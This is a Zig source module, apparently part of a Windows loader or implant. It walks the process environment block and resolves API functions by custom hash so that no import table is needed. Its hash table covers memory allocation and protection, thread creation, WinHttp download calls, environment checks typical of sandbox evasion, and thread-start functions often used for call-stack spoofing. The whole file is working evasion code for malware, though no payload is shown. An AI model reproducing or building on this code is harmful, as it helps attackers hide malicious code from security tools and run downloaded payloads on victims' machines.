const std = @import("std");
const common = @import("../common.zig");
const defs = @import("definitions.zig");
const dbg = common.dbg;

pub fn additiveHash(name: []const u8) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |b| {
        h = h +% @as(u32, b);
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

pub fn additiveHashCI16(name: []const u16) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |ch| {
        const c = if (ch >= 'A' and ch <= 'Z') ch + 32 else ch;
        h = h +% @as(u32, @truncate(c));
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

pub inline fn getPEB() *const defs.PEB {
    return asm volatile ("mov %%gs:0x60, %[peb]"
        : [peb] "=r" (-> *const defs.PEB),
    );
}

pub fn resolveModule(dll_hash: u32) ?*anyopaque {
    const peb = getPEB();
    var current = peb.Ldr.InLoadOrderModuleList.Flink;
    while (@intFromPtr(current) != @intFromPtr(&peb.Ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *defs.LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(defs.LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));
        if (entry.BaseDllName.Buffer == null) continue;
        const dll_name = entry.BaseDllName.Buffer.?[0 .. entry.BaseDllName.Length / 2];
        if (additiveHashCI16(dll_name) == dll_hash) {
            return entry.DllBase;
        }
    }
    return null;
}

pub fn resolveAPI(dll_hash: u32, func_hash: u32) ?*anyopaque {
    const peb = getPEB();
    var current = peb.Ldr.InLoadOrderModuleList.Flink;
    while (@intFromPtr(current) != @intFromPtr(&peb.Ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *defs.LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(defs.LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));
        if (entry.BaseDllName.Buffer == null) continue;
        const dll_name = entry.BaseDllName.Buffer.?[0 .. entry.BaseDllName.Length / 2];
        if (additiveHashCI16(dll_name) == dll_hash) {
            const base = @intFromPtr(entry.DllBase);
            const dos = @as(*const defs.IMAGE_DOS_HEADER, @ptrFromInt(base));
            const nt = @as(*const defs.IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));
            const export_dir_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
            const export_dir_size = nt.OptionalHeader.DataDirectory[0].Size;
            if (export_dir_rva == 0) continue;
            const export_dir = @as(*const defs.IMAGE_EXPORT_DIRECTORY, @ptrFromInt(base + export_dir_rva));
            const name_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfNames));
            const func_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfFunctions));
            const ordinals = @as([*]const u16, @ptrFromInt(base + export_dir.AddressOfNameOrdinals));
            for (0..export_dir.NumberOfNames) |i| {
                const func_name = std.mem.span(@as([*:0]const u8, @ptrFromInt(base + name_rvas[i])));
                if (additiveHash(func_name) == func_hash) {
                    const func_rva = func_rvas[ordinals[i]];
                    // Check if it's a forwarded export
                    if (func_rva >= export_dir_rva and func_rva < export_dir_rva + export_dir_size) {
                        const forwarder_str = std.mem.span(@as([*:0]const u8, @ptrFromInt(base + func_rva)));
                        dbg("Resolving forwarder: {s}", .{forwarder_str});
                        
                        var dot_idx: usize = 0;
                        while (dot_idx < forwarder_str.len and forwarder_str[dot_idx] != '.') : (dot_idx += 1) {}
                        if (dot_idx >= forwarder_str.len) return null;

                        const dll_part = forwarder_str[0..dot_idx];
                        const func_part = forwarder_str[dot_idx + 1 ..];

                        // Hash for DLL (case-insensitive + ".dll")
                        var new_dll_h: u32 = 0x1F2E3D4C;
                        for (dll_part) |b| {
                            const c = if (b >= 'A' and b <= 'Z') b + 32 else b;
                            new_dll_h = new_dll_h +% @as(u32, c);
                            new_dll_h = new_dll_h *% 0x1003F;
                            new_dll_h ^= new_dll_h >> 11;
                        }
                        for (".dll") |b| {
                            new_dll_h = new_dll_h +% @as(u32, b);
                            new_dll_h = new_dll_h *% 0x1003F;
                            new_dll_h ^= new_dll_h >> 11;
                        }

                        // Hash for Function (case-sensitive)
                        const new_func_h = additiveHash(func_part);
                        
                        // Recursive resolve
                        return resolveAPI(new_dll_h, new_func_h);
                    }
                    const addr = base + func_rva;
                    // dbg("Resolved API: {s} -> 0x{X}", .{func_name, addr});
                    return @ptrFromInt(addr);
                }
            }
        }
    }
    return null;
}

// ===================================================================
// DLL Hashes
// ===================================================================
pub const H_KERNEL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("kernel32.dll"));
pub const H_SHELL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"));
pub const H_NTDLL = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("ntdll.dll"));
pub const H_USER32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"));
pub const H_WIN32U = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("win32u.dll"));
pub const H_ADVAPI32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"));
pub const H_GDI32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"));

// ===================================================================
// Function Hashes
// ===================================================================
pub const H_VIRTUALALLOC = additiveHash("VirtualAlloc");
pub const H_VIRTUALPROTECT = additiveHash("VirtualProtect");
pub const H_CREATETHREAD = additiveHash("CreateThread");
pub const H_WAITFORSINGLEOBJECT = additiveHash("WaitForSingleObject");
pub const H_HEAPCREATE = additiveHash("HeapCreate");
pub const H_HEAPALLOC = additiveHash("HeapAlloc");
pub const H_HEAPDESTROY = additiveHash("HeapDestroy");
pub const H_CLOSEHANDLE = additiveHash("CloseHandle");
pub const H_GETCOMMANDLINEW = additiveHash("GetCommandLineW");
pub const H_COMMANDLINETOARGVW = additiveHash("CommandLineToArgvW");
pub const H_LOCALFREE = additiveHash("LocalFree");
pub const H_GETSYSTEMINFO = additiveHash("GetSystemInfo");
pub const H_GLOBALMEMORYSTATUSEX = additiveHash("GlobalMemoryStatusEx");
pub const H_GETDISKFREESPACEEXW = additiveHash("GetDiskFreeSpaceExW");
pub const H_GETTICKCOUNT64 = additiveHash("GetTickCount64");
pub const H_SLEEP = additiveHash("Sleep");
pub const H_LOADLIBRARYW = additiveHash("LoadLibraryW");
pub const H_NTALLOCATEVIRTUALMEMORY = additiveHash("NtAllocateVirtualMemory");
pub const H_NTCREATETHREADEX = additiveHash("NtCreateThreadEx");
pub const H_REGISTERCLASSW = additiveHash("RegisterClassW");
pub const H_CREATEWINDOWEXW = additiveHash("CreateWindowExW");
pub const H_SETTIMER = additiveHash("SetTimer");
pub const H_GETMESSAGEW = additiveHash("GetMessageW");
pub const H_TRANSLATEMESSAGE = additiveHash("TranslateMessage");
pub const H_DISPATCHMESSAGEW = additiveHash("DispatchMessageW");
pub const H_DEFWINDOWPROCW = additiveHash("DefWindowProcW");
pub const H_POSTQUITMESSAGE = additiveHash("PostQuitMessage");
pub const H_DESTROYWINDOW = additiveHash("DestroyWindow");
pub const H_NTQUERYINFORMATIONPROCESS = additiveHash("NtQueryInformationProcess");
pub const H_NTDELAYEXECUTION = additiveHash("NtDelayExecution");
pub const H_NTPROTECTVIRTUALMEMORY = additiveHash("NtProtectVirtualMemory");
pub const H_GETVERSION = additiveHash("GetVersion");
pub const H_GETSYSTEMMETRICS = additiveHash("GetSystemMetrics");
pub const H_GETDESKTOPWINDOW = additiveHash("GetDesktopWindow");
pub const H_REGOPENKEYEXW = additiveHash("RegOpenKeyExW");
pub const H_REGCLOSEKEY = additiveHash("RegCloseKey");
pub const H_GETSTOCKOBJECT = additiveHash("GetStockObject");
pub const H_CREATEFILEW = additiveHash("CreateFileW");

pub const H_RTLUSERTHREADSTART = additiveHash("RtlUserThreadStart");
pub const H_BASETHREADINITTHUNK = additiveHash("BaseThreadInitThunk");

// ===================================================================
// WinHttp Hashes
// ===================================================================
pub const H_WINHTTP = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("winhttp.dll"));
pub const H_WINHTTPOPEN = additiveHash("WinHttpOpen");
pub const H_WINHTTPCONNECT = additiveHash("WinHttpConnect");
pub const H_WINHTTPOPENREQUEST = additiveHash("WinHttpOpenRequest");
pub const H_WINHTTPSENDREQUEST = additiveHash("WinHttpSendRequest");
pub const H_WINHTTPRECEIVERESPONSE = additiveHash("WinHttpReceiveResponse");
pub const H_WINHTTPQUERYDATAAVAILABLE = additiveHash("WinHttpQueryDataAvailable");
pub const H_WINHTTPREADDATA = additiveHash("WinHttpReadData");
pub const H_WINHTTPCLOSEHANDLE = additiveHash("WinHttpCloseHandle");

